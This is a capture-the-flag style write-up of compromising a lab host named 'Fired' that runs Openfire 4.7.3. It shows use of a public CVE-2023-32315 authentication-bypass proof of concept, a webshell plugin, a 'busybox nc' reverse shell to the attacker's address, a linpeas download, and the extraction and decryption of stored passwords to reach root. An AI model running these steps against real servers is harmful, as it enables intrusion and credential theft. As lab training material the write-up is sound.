# Fired

## Initial access

Ran an automated enumeration scan against the target host.

```
sudo autorecon 192.168.236.96
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0))
- **9090** — HTTP (Jetty)
  - Additional webpages:
    - `http://192.168.236.96:9090/images/`
    - `http://192.168.236.96:9090/js/`
    - `http://192.168.236.96:9090/setup/`
    - `http://192.168.236.96:9090/style/`
    - `http://192.168.236.96:9090/decorators/`
- **9091** — HTTPS (Jetty)
  - Seems to be the same web pages as port 9090, just hosted with HTTPS

Navigated to `http://192.168.236.96:9090`, which redirected to `http://192.168.236.96:9090/login.jsp`. This is an **Openfire** login page running version 4.7.3.

Searched for vulnerabilities against Openfire 4.7.3 and found CVE-2023-32315, an authentication bypass vulnerability.

Found a proof-of-concept exploit script: [GitHub Advisory — Administration Console authentication bypass (GHSA-gw42-f939-fhvm)](https://github.com/igniterealtime/Openfire/security/advisories/GHSA-gw42-f939-fhvm)

Ran the proof-of-concept exploit script to create a new Openfire admin account:

```
python3 CVE-2023-32315.py -t http://192.168.236.96:9090
...
[..] Checking target: http://192.168.236.96:9090
Successfully retrieved JSESSIONID: node03s54yg968v7z1ju9ibvv9ikt31.node0 + csrf: hwLoyT4aXDDwXGU
User added successfully: url: http://192.168.236.96:9090 username: h103e4 password: f6ekk3
```

Logged in at `http://192.168.236.96:9090/login.jsp` using the newly created credentials (`h103e4:f6ekk3`).

Uploaded `openfire-management-tool-plugin.jar` at `http://192.168.236.96:9090/plugin-admin.jsp`.

Accessed the webshell at `http://192.168.236.96:9090/plugins/openfire-management-tool-plugin/cmd.jsp?action=command`. Executed `whoami` as the `openfire` user, spawned a reverse shell, and caught it with `penelope`:

```
busybox nc 192.168.45.208 4444 -e bash

# penelope
openfire@openfire:/$ whoami
openfire
```

Most other reverse shell commands were restricted, so `busybox nc` was used instead.

Retrieved the `local.txt` flag:

```
openfire@openfire:/$ cd ~
openfire@openfire:/home/openfire$ cat local.txt
0649b80ecc04d4ac37c0be76f5459dfa
```

## Privilege escalation

Uploaded `linpeas.sh` for enumeration. On the attacking machine, started a Python HTTP server:

```
# Host
python3 -m http.server 9001

ip a
inet 192.168.45.208/24

# Target
openfire@openfire:/home/openfire$ cd /tmp
openfire@openfire:/tmp$ which wget
/bin/wget

openfire@openfire:/tmp$ wget http://192.168.45.208:9001/linux/enum/linpeas.sh
```

Ran `linpeas.sh` to enumerate privilege escalation vectors:

```
openfire@openfire:/tmp$ chmod +x linpeas.sh
openfire@openfire:/tmp$ ./linpeas.sh
```

Nothing of note was found.

Searched online for Openfire database credential locations. When the built-in HSQLDB embedded database is selected during setup, Openfire stores user accounts and encrypted passwords in a plaintext SQL script file at `/var/lib/openfire/embedded-db/openfire.script` on Linux:

```
2. User & Admin Passwords (Embedded Database)
If you selected the built-in HSQLDB embedded database during setup, Openfire stores user accounts and encrypted passwords in a plaintext SQL script file:
	• embedded-db/openfire.script. Typically found at /var/lib/openfire/embedded-db/openfire.script on Linux or C:\Program Files\Openfire\embedded-db\openfire.script on Windows.
	• How passwords are stored. Look for INSERT INTO OFUSER statements to find usernames and their Blowfish-encrypted passwords (encryptedPassword), and look for the passwordKey entry in INSERT INTO OFPROPERTY for the encryption key.
```

Read `/var/lib/openfire/embedded-db/openfire.script`:

```
openfire@openfire:/var/lib/openfire/embedded-db$ cat openfire.script
...

INSERT INTO OFUSER VALUES('admin','6jmt6vI3cX8BhPXACt7iIBDmnnk=','sEU7/ff4Xd8fOsyjGDfihEhWcmU=','PhvPjr5SE6pjsLlK5nP0/e7mdVKZ+zvr',4096,NULL,'a52a48e57def1a851c91e768042c5bf6078a0cac311d03fd47de71e23bdef5062cbb6f8d836d718d','Administrator','admin@example.com','001719558153170','0')
...
INSERT INTO OFPROPERTY VALUES('mail.smtp.password','OpenFireAtEveryone',0,NULL)
...
INSERT INTO OFPROPERTY VALUES('mail.smtp.username','root',0,NULL)
...
INSERT INTO OFPROPERTY VALUES('passwordKey','EOAJUe2Sqdlfqjk',0,NULL)
```

This revealed useful information for password retrieval, as documented at [GitHub — openfire-password-decrypt](https://github.com/shakaw/openfire-password-decrypt). An SMTP password was also found for the `root` user: `OpenFireAtEveryone`.

Searched online for the database schema to identify the `ofUser` table fields:

```
CREATE TABLE ofUser (
  username              VARCHAR(64)     NOT NULL,
  storedKey             VARCHAR(32),
  serverKey             VARCHAR(32),
  salt                  VARCHAR(32),
  iterations            INTEGER,
  plainPassword         VARCHAR(32),
  encryptedPassword     VARCHAR(255),
  name                  VARCHAR(100),
  email                 VARCHAR(100),
  creationDate          VARCHAR(15)     NOT NULL,
  modificationDate      VARCHAR(15)     NOT NULL,
  CONSTRAINT ofUser_pk PRIMARY KEY (username)
);
```

Credit: [Openfire v4.7.3 database schema (GitHub)](https://github.com/igniterealtime/Openfire/blob/v4.7.3/distribution/src/database/openfire_hsqldb.sql)

The `encryptedPassword` and `passwordKey` were decrypted at [keydecryptor.com — Openfire decryption tool](https://keydecryptor.com/decryption-tools/openfire):

- Input Text: `a52a48e57def1a851c91e768042c5bf6078a0cac311d03fd47de71e23bdef5062cbb6f8d836d718d`
- Password Key: `EOAJUe2Sqdlfqjk`
- Output: `PwnThePlanet@99`

Attempted to log in as `root` with the decrypted password — authentication failed. Then tried the SMTP password found in the database:

```
openfire@openfire:/tmp$ su root
Password: PwnThePlanet@99
su: Authentication failure

openfire@openfire:/tmp$ su root
Password: OpenFireAtEveryone
root@openfire:/tmp# whoami
root
```

The SMTP password `OpenFireAtEveryone` was the correct `root` password.

Retrieved the `proof.txt` flag:

```
root@openfire:/tmp# cd /root
root@openfire:~# cat proof.txt
beaa87e6010c062810864833bf2aab10
```
